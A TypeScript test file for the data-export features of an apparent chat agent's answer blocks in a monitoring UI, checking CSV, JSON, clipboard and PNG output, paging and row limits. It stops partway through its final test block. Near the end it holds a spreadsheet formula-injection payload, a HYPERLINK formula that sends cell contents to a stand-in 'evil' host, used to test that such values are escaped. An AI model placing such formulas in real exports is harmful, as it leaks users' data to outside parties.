import {
  XbotCell, XbotColumn, XbotComparisonBlock, XbotDataPage, XbotDataPageError, XbotDataPageRequest, XbotDataRef, XbotDistributionBlock,
  XbotMessage, XbotMessageBlock, XbotPoint, XbotRelationsBlock, XbotTableBlock, XbotTextBlock, XbotTimeseriesBlock, XbotValueBlock,
} from "@dto/pyxbot-agent.dto";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { prerender } from "react-dom/static";
import { beforeEach, describe, expect, it, vi } from "vitest";
import allBlocks from "./__fixtures__/message-all-blocks.json";
import { DistributionView } from "../agent/blocks/DistributionBlock";
import { relationTree } from "../agent/blocks/RelationsBlock";
import { EMPTY_TABLE_TEXT, TableBlock } from "../agent/blocks/TableBlock";
import { TimeseriesBlock } from "../agent/blocks/TimeseriesBlock";
import { distPanels, distributionExport, ItemsState, objectValues } from "../agent/distribution";
import { exportActions, keepWhole, liveSignal } from "../agent/ExportBar";
import {
  comparisonExport, dataUrlBlob, distinctNames, exportCellText, relationsExport, spreadsheetText, seriesExport, tableExport, textExport, toCsv, toTsv,
  tsvField, XbotExport, valueExport,
} from "../agent/exportData";
import { Label } from "src/data/Label";
import { timeText } from "../agent/format";
import { XbotLoadPage } from "../agent/host";
import { CHART_POINTS_MAX, EXPORT_ROWS_MAX } from "../agent/pages";
import { copiesInCorner } from "../agent/XbotAnswerTools";
import { XbotAnswer } from "../agent/XbotAnswer";

// stands in for the browser plumbing (clipboard, saved files, notifications); everything before it is real code
const took = vi.hoisted(() => ({
  copied: [] as string[],
  saved: [] as { name: string; blob: Blob }[],
  said: [] as { level: string; text: string }[],
  decimal: ".",
}));

vi.mock("../takeAway", () => ({
  writeClipboard: (text: string) => {
    took.copied.push(text);
    return Promise.resolve(true);
  },
  saveFile: (blob: Blob, name: string) => {
    took.saved.push({ name, blob });
    return Promise.resolve();
  },
  separators: () => Promise.resolve({ list: ";", decimal: took.decimal }),
  notify: (level: string, text: string) => {
    took.said.push({ level, text });
    return Promise.resolve();
  },
}));

vi.mock("src/util/Glob", () => ({
  GLOB: {
    get userInfo() {
      return { configuration: { decimalSeparator: took.decimal } };
    },
    decimalSeparator: ".",
  },
}));

// Plotly draws into a browser and will not load without one.
vi.mock("../agent/charts/plot", async () => {
  const { createElement: h } = await import("react");
  return {
    SeriesPlot: () => h("div", { className: "stand-in-series" }),
    chartImage: () => Promise.resolve(new Blob(["png"], { type: "image/png" })),
  };
});

const MESSAGE = allBlocks as unknown as XbotMessage;
const THREAD = MESSAGE.thread_id;

function blockOf<B extends XbotMessageBlock>(type: string): B {
  return MESSAGE.blocks.find((block) => block.type === type) as B;
}

const VALUE = blockOf<XbotValueBlock>("value");
const TABLE = blockOf<XbotTableBlock>("table");
const COMPARISON = blockOf<XbotComparisonBlock>("comparison");
const SERIES = blockOf<XbotTimeseriesBlock>("timeseries");
const DISTRIBUTION = blockOf<XbotDistributionBlock>("distribution");
const RELATIONS = blockOf<XbotRelationsBlock>("relations");
const TEXT = blockOf<XbotTextBlock>("text");

beforeEach(() => {
  took.copied.length = 0;
  took.saved.length = 0;
  took.said.length = 0;
  took.decimal = ".";
});

function page(ref: string, query: XbotDataPageRequest, total: number, over: Partial<XbotDataPage>): XbotDataPage {
  const next = query.offset + query.limit < total ? query.offset + query.limit : null;
  return {
    schema_version: "agent.data-page/1",
    ref,
    kind: "rows",
    offset: query.offset,
    limit: query.limit,
    total,
    next_offset: next,
    state: "present",
    access_checked_at: 0,
    ...over,
  };
}

/** A service holding `all` rows; every page asked for is written down. */
function rowService(all: XbotCell[][], columns?: XbotColumn[], failAt?: number) {
  const asked: XbotDataPageRequest[] = [];
  const load: XbotLoadPage = (_thread, ref, query) => {
    asked.push(query);
    if (failAt !== undefined && query.offset >= failAt) {
      const refused: XbotDataPageError = { schema_version: "agent.data-page/1", error: { code: "forbidden", message: "no" } };
      return Promise.resolve(refused);
    }
    return Promise.resolve(page(ref, query, all.length, { rows: all.slice(query.offset, query.offset + query.limit), columns }));
  };
  return { load, asked };
}

/** A service holding one series of `count` points, one an hour. */
function pointService(count: number, start = 1790200800000) {
  const asked: XbotDataPageRequest[] = [];
  const all: XbotPoint[] = Array.from({ length: count }, (_, at) => [start + at * 3600000, at]);
  const load: XbotLoadPage = (_thread, ref, query) => {
    asked.push(query);
    return Promise.resolve(page(ref, query, all.length, { kind: "points", points: all.slice(query.offset, query.offset + query.limit) }));
  };
  return { load, asked, all };
}

/** The whole table the fixture's first six rows belong to: 57 rows. */
function tableRows(count: number): XbotCell[][] {
  const inline = TABLE.config.rows_inline;
  return Array.from({ length: count }, (_, at) => (at < inline.length
    ? inline[at]
    : [{ text: `vm-${at}`, item_id: `vm-${at}` }, 1 + at / 10, { text: "ok", status: "ok" }, 1790237400000]));
}

// eslint-disable-next-line @typescript-eslint/no-explicit-any
type Json = Record<string, any>;

/** The same export every time it is asked for. */
function given(exp: XbotExport): () => Promise<XbotExport> {
  return () => Promise.resolve(exp);
}

async function csvOf(exp: XbotExport): Promise<{ name: string; lines: string[] }> {
  await exportActions(given(exp), { name: exp.name }).csv();
  const file = took.saved[took.saved.length - 1];
  return { name: file.name, lines: (await file.blob.text()).split("\r\n") };
}

async function jsonOf(exp: XbotExport): Promise<{ name: string; body: Json }> {
  await exportActions(given(exp), { name: exp.name }).json();
  const file = took.saved[took.saved.length - 1];
  return { name: file.name, body: JSON.parse(await file.blob.text()) };
}

/** The data lines of a CSV file: below the separator line, the three notes and the head. */
function dataLines(lines: string[]): string[] {
  return lines.slice(5).filter(Boolean);
}

describe("a value", () => {
  it("is one row with the columns it has, and the number with every digit", async () => {
    const exp = valueExport(VALUE);
    expect(exp.header).toEqual(["Object", "Measure", "Window", "Value", "Unit", "Shown as"]);
    expect(exp.rows).toEqual([["app01", "CPU", "today so far", 25, "%", "25 %"]]);
    const { name, lines } = await csvOf(exp);
    expect(name).toMatch(/^xbot-cpu-of-app01-\d{4}-\d{2}-\d{2}\.csv$/);
    // Blob.text() drops the byte order mark when it decodes; the bytes still start with it, for Excel.
    const bytes = new Uint8Array(await took.saved[0].blob.arrayBuffer());
    expect(Array.from(bytes.slice(0, 3))).toEqual([0xef, 0xbb, 0xbf]);
    expect(lines[0]).toBe("sep=;");
    expect(lines[1]).toBe("# XorMon Xbot export - CPU of app01");
    expect(lines[3]).toBe("# 1 value (complete)");
    expect(lines[4]).toBe("Object;Measure;Window;Value;Unit;Shown as");
    expect(dataLines(lines)).toEqual(["app01;CPU;today so far;25;%;25 %"]);
  });

  it("gives a program the keys, the unit and the window", async () => {
    const { name, body } = await jsonOf(valueExport(VALUE));
    expect(name).toMatch(/^xbot-cpu-of-app01-\d{4}-\d{2}-\d{2}\.json$/);
    expect(body.title).toBe("CPU of app01");
    expect(body.block).toBe("value");
    expect(body.value).toEqual({ number: 25, unit: "%", text: "25 %" });
    expect(body.subject).toEqual({ label: "app01", item_id: "vm-1001", kind: "vm", platform: "vmware" });
    expect(body.measure).toEqual({ label: "CPU", unit: "%", key: "cpu_usage_percent", unit_key: "percent" });
    expect(body.window).toEqual({ label: "today so far", from: 1790200800000, to: 1790237700000, timezone: "Europe/Prague", assumed: false });
    expect(body.complete).toBe(true);
  });
});

describe("a comparison", () => {
  it("is one row per side and the difference below them", async () => {
    const exp = comparisonExport(COMPARISON);
    expect(exp.header).toEqual(["Object", "Window", "Measure", "Value", "Unit", "Shown as"]);
    expect(exp.rows).toEqual([
      ["app01", "today so far", "CPU", 25, "%", "25 %"],
      ["app02", "today so far", "CPU", 12, "%", "12 %"],
      ["Difference", "", "CPU", 13, "%", "app01 is 13 % higher"],
    ]);
    const { lines } = await csvOf(exp);
    expect(lines[3]).toBe("# 2 sides (complete)");
    const { body } = await jsonOf(exp);
    expect(body.sides.map((side: Json) => side.value.number)).toEqual([25, 12]);
    expect(body.delta).toEqual({ number: 13, unit: "%", percent: null, direction: "up", text: "app01 is 13 % higher" });
  });
});

describe("a table", () => {
  it("keeps every cell in JSON when column keys repeat next to a key that looks like a repeat", async () => {
    const col = (key: string): XbotColumn => ({ key, label: key, unit: null, unit_key: null, kind: "number" });
    const block: XbotTableBlock = {
      ...TABLE,
      config: { ...TABLE.config, columns: [col("a"), col("a"), col("a_2")], rows_inline: [[1, 2, 3]], total_rows: 1, offset: 0, data_ref: null },
    };
    const exp = await tableExport(block, { threadId: THREAD });
    const json = exp.json as { columns: { key: string }[]; rows: Record<string, unknown>[] };
    // counter-example: "a, a_2, a_2" wrote the second cell over the third
    expect(json.columns.map((column) => column.key)).toEqual(["a", "a_3", "a_2"]);
    expect(json.rows[0]).toEqual({ a: 1, a_3: 2, a_2: 3 });
    // the chart's heads use the same rule
    expect(distinctNames(["x", "x", "x #2", "x"], " #")).toEqual(["x", "x #3", "x #2", "x #4"]);
    expect(distinctNames(["x", "y", "x"], "_")).toEqual(["x", "y", "x_2"]);
  });

  it("reads every page behind the block before it is saved, in the largest pages there are", async () => {
    const service = rowService(tableRows(57));
    const exp = await tableExport(TABLE, { threadId: THREAD, loadPage: service.load });
    expect(service.asked).toEqual([{ offset: 6, limit: 1000, series_index: null }]);
    expect(exp.rows).toHaveLength(57);
    expect(exp.complete).toBe(true);
    expect(exp.note).toBe("57 rows (complete)");
    expect(exp.header).toEqual(["VM", "Average CPU (%)", "Health", "Last sample"]);
    expect(exp.rows[0]).toEqual(["app01", 25, "ok", timeText(1790237400000, "Europe/Prague")]);
    // A cell without a value stays empty, never "–".
    expect(exp.rows[5]).toEqual(["mail01", 3.25, "ok", null]);
    expect(exp.rows[56][0]).toBe("vm-56");
    const { lines } = await csvOf(exp);
    expect(lines[4]).toBe("VM;Average CPU (%);Health;Last sample");
    expect(dataLines(lines)).toHaveLength(57);
    expect(dataLines(lines)[5]).toBe("mail01;3.25;ok;");
  });

  it("writes numbers with the reader's decimal separator", async () => {
    took.decimal = ",";
    const exp = await tableExport(TABLE, { threadId: THREAD, loadPage: rowService(tableRows(57)).load });
    const { lines } = await csvOf(exp);
    expect(dataLines(lines)[1]).toBe(`web03;22,4;ok;${timeText(1790237400000, "Europe/Prague")}`);
  });

  it("gives a program every row under the column keys, with the raw values", async () => {
    const exp = await tableExport(TABLE, { threadId: THREAD, loadPage: rowService(tableRows(57)).load });
    const { body } = await jsonOf(exp);
    expect(body.columns[1]).toEqual({ key: "cpu_avg", label: "Average CPU", unit: "%", unit_key: "percent", kind: "number" });
    expect(body.rows).toHaveLength(57);
    expect(body.rows[0]).toEqual({
      name: { text: "app01", item_id: "vm-1001", link: "/virtualization/vmware/vm?item_id=vm-1001" },
      cpu_avg: 25,
      health: { text: "ok", status: "ok" },
      last_sample: 1790237400000,
    });
    expect(body.window.timezone).toBe("Europe/Prague");
    expect(body.order).toBe("average CPU, highest first");
    expect(body.total_rows).toBe(57);
  });

  it("copies every row, read first, as a table that pastes into a spreadsheet", async () => {
    const service = rowService(tableRows(57));
    const collect = () => tableExport(TABLE, { threadId: THREAD, loadPage: service.load });
    await exportActions(collect, { name: "Busiest VMs by CPU" }).copy();
    const lines = took.copied[0].split("\n");
    expect(lines[0]).toBe("XorMon Xbot - Busiest VMs by CPU");
    expect(lines[1]).toBe("57 rows (complete)");
    expect(lines[3]).toBe("VM\tAverage CPU (%)\tHealth\tLast sample");
    expect(lines.slice(4)).toHaveLength(57);
    expect(took.said).toEqual([{ level: "success", text: "Copied 57 rows (complete)" }]);
  });

  it("stops at the limit and says so in the file and in its name", async () => {
    const exp = await tableExport(TABLE, { threadId: THREAD, loadPage: rowService(tableRows(57)).load }, { maxRows: 30 });
    expect(exp.rows).toHaveLength(30);
    expect(exp.complete).toBe(false);
    expect(exp.note).toBe("30 of 57 rows - INCOMPLETE: the export stops at 30 rows.");
    const { name, lines } = await csvOf(exp);
    expect(name).toMatch(/-INCOMPLETE\.csv$/);
    expect(lines[3]).toBe("# 30 of 57 rows - INCOMPLETE: the export stops at 30 rows.");
    expect(took.said[took.said.length - 1].level).toBe("warn");
  });

  it("stops at 50,000 rows when nothing smaller is asked for", async () => {
    const all: XbotCell[][] = Array.from({ length: 60000 }, (_, at) => [`vm-${at}`, at]);
    const service = rowService(all);
    const block = {
      ...TABLE,
      config: { ...TABLE.config, rows_inline: all.slice(0, 20), total_rows: 60000, data_ref: { ...TABLE.config.data_ref, total: 60000 } },
    } as XbotTableBlock;
    const exp = await tableExport(block, { threadId: THREAD, loadPage: service.load });
    expect(EXPORT_ROWS_MAX).toBe(50000);
    expect(exp.rows).toHaveLength(50000);
    expect(exp.rows[49999][0]).toBe("vm-49999");
    expect(service.asked).toHaveLength(50);
    expect(exp.note).toBe("50,000 of 60,000 rows - INCOMPLETE: the export stops at 50,000 rows.");
  });

  it("says when the rest is no longer kept, and asks for nothing", async () => {
    const service = rowService(tableRows(57));
    const block = { ...TABLE, config: { ...TABLE.config, data_ref: { ...TABLE.config.data_ref, state: "expired" } } } as XbotTableBlock;
    const exp = await tableExport(block, { threadId: THREAD, loadPage: service.load });
    expect(service.asked).toEqual([]);
    expect(exp.rows).toHaveLength(6);
    expect(exp.missing).toBe(51);
    expect(exp.note).toBe("6 of 57 rows - INCOMPLETE: the rest of the table is no longer kept; ask again to read it anew.");
  });

  it("keeps what it read when a page is refused, and says why the rest is missing", async () => {
    const all: XbotCell[][] = Array.from({ length: 3000 }, (_, at) => [`vm-${at}`, at]);
    const block = {
      ...TABLE,
      config: { ...TABLE.config, rows_inline: all.slice(0, 6), total_rows: 3000, data_ref: { ...TABLE.config.data_ref, total: 3000 } },
    } as XbotTableBlock;
    const exp = await tableExport(block, { threadId: THREAD, loadPage: rowService(all, undefined, 1006).load });
    expect(exp.rows).toHaveLength(1006);
    expect(exp.note).toBe("1,006 of 3,000 rows - INCOMPLETE: you can no longer see some of the objects in this table, so the rest is not shown.");
  });

  it("says so when the chat gives it no way to read the rest", async () => {
    const exp = await tableExport(TABLE, { threadId: THREAD });
    expect(exp.rows).toHaveLength(6);
    expect(exp.note).toBe("6 of 57 rows - INCOMPLETE: the rest cannot be read from here.");
  });

  it("has the buttons in its foot, and beside the button of a folded table too", () => {
    const open = renderToStaticMarkup(createElement(TableBlock, { block: TABLE, host: { threadId: THREAD } }));
    expect(open).toContain('<div class="xm-chat-block-export xm-xbot-export" data-export="copy csv json">');
    expect(open.indexOf("xm-xbot-export")).toBeGreaterThan(open.indexOf("xm-xbot-table-foot"));
    const folded = { ...TABLE, config: { ...TABLE.config, collapsed: true } } as XbotTableBlock;
    const html = renderToStaticMarkup(createElement(TableBlock, { block: folded, host: { threadId: THREAD } }));
    expect(html).toContain("Show 57 rows");
    expect(html).toContain('data-export="copy csv json"');
  });
});

describe("a chart over time", () => {
  function twoSeries(ref: XbotDataRef | null): XbotTimeseriesBlock {
    const first = SERIES.config.series[0];
    const inline: XbotPoint[] = Array.from({ length: 200 }, (_, at) => [1790200800000 + at * 3600000, at]);
    return {
      ...SERIES,
      config: {
        ...SERIES.config,
        series: [
          { ...first, label: "app01 · CPU", points_inline: inline, data_ref: ref },
          {
            ...first,
            label: "app02 · CPU",
            // Half an hour after the first series: its own rows, blank for the other.
            points_inline: [[1790202600000, 7.5], [1790206200000, null]],
            data_ref: null,
          },
        ],
      },
    };
  }

  it("lays the points out one row per moment and one column per series, a gap left blank", async () => {
    const exp = await seriesExport(SERIES, { threadId: THREAD });
    expect(exp.header).toEqual(["Time (Europe/Prague)", "app01 · CPU (%)"]);
    expect(exp.rows).toHaveLength(10);
    expect(exp.rows[0]).toEqual([timeText(1790200800000, "Europe/Prague"), 14]);
    expect(exp.rows[9]).toEqual([timeText(1790233200000, "Europe/Prague"), null]);
    expect(exp.note).toBe("10 points in 1 series (complete)");
    const { lines } = await csvOf(exp);
    expect(dataLines(lines)[9]).toBe(`${timeText(1790233200000, "Europe/Prague")};`);
  });

  it("reads every point of a series behind its data ref, and merges the series by time", async () => {
    const service = pointService(450);
    const ref: XbotDataRef = { ref: "r_4", kind: "points", total: 450, series_index: 0, page_size: 200, state: "present" };
    const exp = await seriesExport(twoSeries(ref), { threadId: THREAD, loadPage: service.load });
    expect(service.asked).toEqual([{ offset: 0, limit: 1000, series_index: 0 }]);
    expect(exp.header).toEqual(["Time (Europe/Prague)", "app01 · CPU (%)", "app02 · CPU (%)"]);
    expect(exp.rows).toHaveLength(452);
    expect(exp.rows[1]).toEqual([timeText(1790202600000, "Europe/Prague"), null, 7.5]);
    expect(exp.rows[451][1]).toBe(449);
    expect(exp.complete).toBe(true);
    expect(exp.note).toBe("452 points in 2 series (complete)");
    const { body } = await jsonOf(exp);
    expect(body.series[0].points).toHaveLength(450);
    expect(body.series[0].points[1]).toEqual({ time: 1790204400000, value: 1 });
    expect(body.series[1].points[1]).toEqual({ time: 1790206200000, value: null });
    expect(body.series[0].measure).toEqual({ label: "CPU", unit: "%", key: "cpu_usage_percent", unit_key: "percent" });
    expect(body.bucket_minutes).toBe(60);
    expect(body.window.timezone).toBe("Europe/Prague");
  });

  it("takes a series the chart has already read in full without asking again", async () => {
    const service = pointService(450);
    const ref: XbotDataRef = { ref: "r_4", kind: "points", total: 450, series_index: 0, page_size: 200, state: "present" };
    const known = { 0: { points: service.all, complete: true, problem: null } };
    const exp = await seriesExport(twoSeries(ref), { threadId: THREAD, loadPage: service.load }, known);
    expect(service.asked).toEqual([]);
    expect(exp.rows).toHaveLength(452);
  });

  it("stops a series at the chart's limit and names the series that is short", async () => {
    const service = pointService(25000);
    const ref: XbotDataRef = { ref: "r_4", kind: "points", total: 25000, series_index: 0, page_size: 200, state: "present" };
    const exp = await seriesExport(twoSeries(ref), { threadId: THREAD, loadPage: service.load });
    expect(CHART_POINTS_MAX).toBe(20000);
    expect(service.asked).toHaveLength(20);
    expect(exp.complete).toBe(false);
    expect(exp.note).toBe("20,002 of 25,002 points - INCOMPLETE: app01 · CPU: the export stops at 20,000 points of a series.");
  });

  it("says a series was not kept", async () => {
    const ref: XbotDataRef = { ref: "r_4", kind: "points", total: 450, series_index: 0, page_size: 200, state: "purged" };
    const exp = await seriesExport(twoSeries(ref), { threadId: THREAD, loadPage: pointService(450).load });
    expect(exp.note).toBe("202 of 452 points - INCOMPLETE: app01 · CPU: the rest of the series was removed; ask again to read it anew.");
  });

  it("has PNG beside the files, and saves the chart under the block's title", async () => {
    const html = renderToStaticMarkup(createElement(TimeseriesBlock, { block: SERIES, host: { threadId: THREAD } }));
    expect(html).toContain('data-export="copy csv json png"');
    const picture = new Blob(["png"], { type: "image/png" });
    await exportActions(() => seriesExport(SERIES, { threadId: THREAD }), { name: "CPU of app01 by hour", png: () => Promise.resolve(picture) }).png();
    expect(took.saved[0].name).toMatch(/^xbot-cpu-of-app01-by-hour-\d{4}-\d{2}-\d{2}\.png$/);
    expect(took.saved[0].blob).toBe(picture);
  });

  it("says so when the chart could not be drawn as a picture", async () => {
    await exportActions(() => seriesExport(SERIES, { threadId: THREAD }), { name: "x", png: () => Promise.resolve(null) }).png();
    expect(took.saved).toEqual([]);
    expect(took.said).toEqual([{ level: "warn", text: "The chart could not be saved as a picture." }]);
  });

  it("turns Plotly's picture into the bytes of a file", async () => {
    const blob = dataUrlBlob("data:image/png;base64,iVBORw0KGgo=");
    expect(blob?.type).toBe("image/png");
    expect(Array.from(new Uint8Array(await blob.arrayBuffer()))).toEqual([137, 80, 78, 71, 13, 10, 26, 10]);
    expect(dataUrlBlob("not a picture")).toBeNull();
    expect(dataUrlBlob("data:image/svg+xml,<svg/>")).toBeNull();
  });
});

describe("a distribution", () => {
  const items = [
    { name: { text: "vm-a", item_id: "i-a" }, platform: "vmware", kind: "vm", value: 12.5 },
    { name: { text: "vm-b", item_id: "i-b" }, platform: "vmware", kind: "vm", value: null },
  ];
  const read: ItemsState = { state: "read", objects: objectValues(items), total: 2, complete: true, problem: null };

  it("keeps its rows per range, now with the same bar as every block", () => {
    const panels = distPanels(DISTRIBUTION.config.histograms, []);
    const exp = distributionExport(DISTRIBUTION, panels, { state: "none", reason: "" }, "histogram");
    expect(exp.header).toEqual(["group", "metric", "platform", "kind", "unit", "interval", "objects", "percent"]);
    expect(exp.rows[0]).toEqual(["vmware · vm · CPU · %", "CPU", "vmware", "vm", "%", "0–20 %", 30, "55 %"]);
    expect(exp.note).toBe("57 objects (complete)");
    const html = renderToStaticMarkup(createElement(DistributionView, {
      block: DISTRIBUTION,
      items: { state: "none", reason: "" },
      view: "histogram",
    }));
    expect(html).toContain('<div class="xm-chat-block-export xm-xbot-export" data-export="copy csv json">');
  });

  it("writes one row per object in the heatmap view, the value as a number", async () => {
    took.decimal = ",";
    const panels = distPanels(DISTRIBUTION.config.histograms, objectValues(items));
    const exp = distributionExport(DISTRIBUTION, panels, read, "heatmap", "average per object");
    expect(exp.rows).toEqual([["i-a", "vm-a", "CPU", 13, "%"], ["i-b", "vm-b", "CPU", "no data", "%"]]);
    const { lines } = await csvOf(exp);
    expect(dataLines(lines)).toEqual(["i-a;vm-a;CPU;13;%", "i-b;vm-b;CPU;no data;%"]);
    const { body } = await jsonOf(exp);
    expect(body.histograms[0].bins[0]).toEqual({ lower: 0, upper: 20, upper_inclusive: false, count: 30 });
    expect(body.histograms[0].unit).toBe("%");
    expect(body.objects).toEqual([
      { item_id: "i-a", name: "vm-a", platform: "vmware", kind: "vm", unit: null, value: 12.5 },
      { item_id: "i-b", name: "vm-b", platform: "vmware", kind: "vm", unit: null, value: null },
    ]);
    expect(body.values).toBe("average per object");
    expect(body.window.label).toBe("today so far");
  });

  it("does not pass an empty heatmap off as complete while the values are still on their way", () => {
    const panels = distPanels(DISTRIBUTION.config.histograms, []);
    const exp = distributionExport(DISTRIBUTION, panels, { state: "reading" }, "heatmap");
    expect(exp.complete).toBe(false);
    expect(exp.note).toBe("0 of 57 objects - INCOMPLETE: the values per object are still being read; try again in a moment.");
  });
});

describe("relations", () => {
  const tree = relationTree(RELATIONS.config);

  it("are one row per object, each with the edge that led to it, the way the edge points", async () => {
    const exp = await relationsExport(RELATIONS, tree, { threadId: THREAD });
    expect(exp.header).toEqual(["Object", "Kind", "Platform", "Asked about", "Level", "From", "Relation", "To"]);
    expect(exp.rows).toEqual([
      ["app01", "vm", "vmware", "yes", 0, "", "", ""],
      ["esx-07", "esxi", "vmware", "", 1, "app01", "runs on", "esx-07"],
      ["cluster-a", "cluster", "vmware", "", 2, "esx-07", "member of", "cluster-a"],
      ["ds-ssd-01", "datastore", "vmware", "", 1, "app01", "stored on", "ds-ssd-01"],
    ]);
    expect(exp.note).toBe("4 objects (complete)");
    const { body } = await jsonOf(exp);
    expect(body.nodes).toHaveLength(4);
    expect(body.nodes[1]).toEqual({ id: "o_7", label: "esx-07", kind: "esxi", platform: "vmware", item_id: "host-207", asked: false });
    expect(body.edges[0]).toEqual({ from: "o_1", to: "o_7", kind: "runs on" });
    expect(body.root.item_id).toBe("vm-1001");
  });

  const columns: XbotColumn[] = [
    { key: "name", label: "Object", unit: null, unit_key: null, kind: "link" },
    { key: "kind", label: "Kind", unit: null, unit_key: null, kind: "text" },
    { key: "depth", label: "Depth", unit: null, unit_key: null, kind: "number" },
  ];
  const related: XbotCell[][] = Array.from({ length: 12 }, (_, at) => [{ text: `obj-${at}`, item_id: `i-${at}` }, "host", 1]);
  const more = (state: XbotDataRef["state"]) => ({
    ...RELATIONS,
    config: { ...RELATIONS.config, data_ref: { ref: "r_6", kind: "nodes", total: 12, series_index: null, page_size: 100, state } },
  }) as XbotRelationsBlock;

  it("read the whole list from its first row when the block names fewer objects than the result holds", async () => {
    const service = rowService(related, columns);
    const exp = await relationsExport(more("present"), tree, { threadId: THREAD, loadPage: service.load });
    expect(service.asked).toEqual([{ offset: 0, limit: 1000, series_index: null }]);
    expect(exp.header).toEqual(["Object", "Kind", "Depth"]);
    expect(exp.rows).toHaveLength(12);
    expect(exp.rows[11]).toEqual(["obj-11", "host", 1]);
    expect(exp.note).toBe("12 related objects (complete)");
    const { body } = await jsonOf(exp);
    expect(body.related.rows[0]).toEqual({ name: { text: "obj-0", item_id: "i-0" }, kind: "host", depth: 1 });
    expect(body.nodes).toHaveLength(4);
  });

  it("stop at the limit and say so", async () => {
    const exp = await relationsExport(more("present"), tree, { threadId: THREAD, loadPage: rowService(related, columns).load }, { maxRows: 5 });
    expect(exp.rows).toHaveLength(5);
    expect(exp.note).toBe("5 of 12 related objects - INCOMPLETE: the export stops at 5 related objects.");
  });

  it("fall back to the tree when the list is no longer kept, and say how much is missing", async () => {
    const service = rowService(related, columns);
    const exp = await relationsExport(more("expired"), tree, { threadId: THREAD, loadPage: service.load });
    expect(service.asked).toEqual([]);
    expect(exp.rows).toHaveLength(4);
    expect(exp.note).toBe("4 of 12 related objects - INCOMPLETE: the rest of the list is no longer kept; ask again to read it anew.");
  });
});

describe("sentences", () => {
  it("are copied as plain text, marks gone, lists kept, and nothing else is offered", async () => {
    const exp = textExport(TEXT);
    expect(exp.text).toBe("app01 is the busiest VM today so far.\n\n- CPU peaked at 46 % at 07:00.\n- 2 of 57 VMs sent no cpu_usage_percent data.");
    await exportActions(given(exp), { name: "answer" }).copy();
    expect(took.copied).toEqual([exp.text]);
    expect(took.said).toEqual([{ level: "success", text: "Copied the text." }]);
  });

  it("keep their sources below them", () => {
    const block = { ...TEXT, config: { markdown: "See the guide.", citations: [{ title: "CPU in XorMon", url: "https://example.com/cpu" }, { title: "Notes", url: null }] } } as XbotTextBlock;
    expect(textExport(block).text).toBe("See the guide.\n\nSources:\n- CPU in XorMon: https://example.com/cpu\n- Notes");
  });
});

describe("the whole answer", () => {
  it("offers Copy · CSV · JSON under every block with data, PNG under the chart, and no second Copy under sentences", async () => {
    // enlarged, so no part of the long answer is folded
    const { prelude } = await prerender(createElement(XbotAnswer, { message: MESSAGE, wide: true }), { progressiveChunkSize: Number.MAX_SAFE_INTEGER });
    const html = await new Response(prelude).text();
    const offered = (id: string) => {
      const start = html.indexOf(`data-block-id="${id}"`);
      const end = html.indexOf("</section>", start);
      const at = html.indexOf("data-export=", start);
      return at > start && at < end ? html.slice(at + 13, html.indexOf('"', at + 13)) : null;
    };
    const byType = Object.fromEntries(MESSAGE.blocks.map((block) => [block.type, offered(block.id)]));
    expect(byType).toEqual({
      // one value has nothing to save as a file: Copy alone
      value: "copy",
      table: "copy csv json",
      comparison: "copy csv json",
      timeseries: "copy csv json png",
      distribution: "copy csv json",
      relations: "copy csv json",
      // the blocks with data already offer Copy, so the sentences do not offer one more
      text: null,
      question: null,
    });
  });

  const drawn = async (message: XbotMessage, wide = true) => {
    const { prelude } = await prerender(createElement(XbotAnswer, { message, wide }), { progressiveChunkSize: Number.MAX_SAFE_INTEGER });
    return new Response(prelude).text();
  };

  it("keeps Copy for the sentences when they are the whole answer: under them enlarged, in the corner in the bubble", async () => {
    const html = await drawn({ ...MESSAGE, blocks: [TEXT] });
    expect(html).toContain('data-export="copy"');
    expect(await drawn({ ...MESSAGE, blocks: [TEXT] }, false)).not.toContain('data-export="copy"');
    expect(copiesInCorner({ ...MESSAGE, blocks: [TEXT] })).toBe(true);
  });

  it("says one line instead of an empty table, offers no files of nothing, and leaves Copy to the sentences", async () => {
    const empty = { ...TABLE, config: { ...TABLE.config, rows_inline: [], total_rows: 0 } };
    const html = await drawn({ ...MESSAGE, blocks: [TEXT, empty] });
    expect(html).toContain(EMPTY_TABLE_TEXT);
    expect(html).not.toContain("xm-xbot-table-grid");
    expect(html).not.toContain('data-export="copy csv json"');
    expect(html).toContain('data-export="copy"');
  });
});

describe("reading a result once", () => {
  it("keeps a whole result for the next press, and tries a short one again", async () => {
    let calls = 0;
    const whole = keepWhole(() => {
      calls += 1;
      return Promise.resolve(valueExport(VALUE));
    });
    await whole();
    await whole();
    expect(calls).toBe(1);
    let shortCalls = 0;
    const short = keepWhole(() => {
      shortCalls += 1;
      return Promise.resolve({ ...valueExport(VALUE), complete: false });
    });
    await short();
    await short();
    expect(shortCalls).toBe(2);
  });

  it("reads with a fresh signal once the earlier one was stopped, and keeps a live one", () => {
    const stop: { current: AbortController | null } = { current: null };
    const first = liveSignal(stop);
    expect(first.aborted).toBe(false);
    expect(liveSignal(stop)).toBe(first);
    // The block went away once (or React mounted it twice): the next press must still read.
    stop.current.abort();
    const next = liveSignal(stop);
    expect(next).not.toBe(first);
    expect(next.aborted).toBe(false);
  });

  it("says the result could not be read, rather than copying or saving nothing", async () => {
    const failing = exportActions(() => Promise.reject(new Error("gone")), { name: "x" });
    await failing.csv();
    await failing.copy();
    expect(took.saved).toEqual([]);
    expect(took.copied).toEqual([]);
    expect(took.said.map((one) => one.text)).toEqual([
      "The result could not be read, so nothing was copied or saved.",
      "The result could not be read, so nothing was copied or saved.",
    ]);
  });
});

/** The cells of a paste as Excel reads them: tab between cells, line break between rows, a field in quotes whole. */
function pastedCells(text: string): string[][] {
  const rows: string[][] = [[]];
  let at = 0;
  while (at <= text.length) {
    let cell = "";
    if (text[at] === '"') {
      at += 1;
      while (at < text.length && !(text[at] === '"' && text[at + 1] !== '"')) {
        cell += text[at];
        at += text[at] === '"' ? 2 : 1;
      }
      at += 1;
    }
    while (at < text.length && text[at] !== "\t" && text[at] !== "\n") {
      cell += text[at];
      at += 1;
    }
    rows[rows.length - 1].push(cell);
    if (text[at] === "\n") {
      rows.push([]);
    }
    at += 1;
  }
  return rows;
}

describe("a file a spreadsheet opens", () => {
  it("takes a name that would start a formula as text", () => {
    expect(spreadsheetText('=HYPERLINK("https://evil/?d="&A2,"details")')).toBe('\'=HYPERLINK("https://evil/?d="&A2,"details")');
    expect(spreadsheetText("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(spreadsheetText("+420 123")).toBe("'+420 123");
    expect(spreadsheetText("  =1+1")).toBe("'  =1+1");
    expect(spreadsheetText("\tcmd")).toBe("'\tcmd");
  });

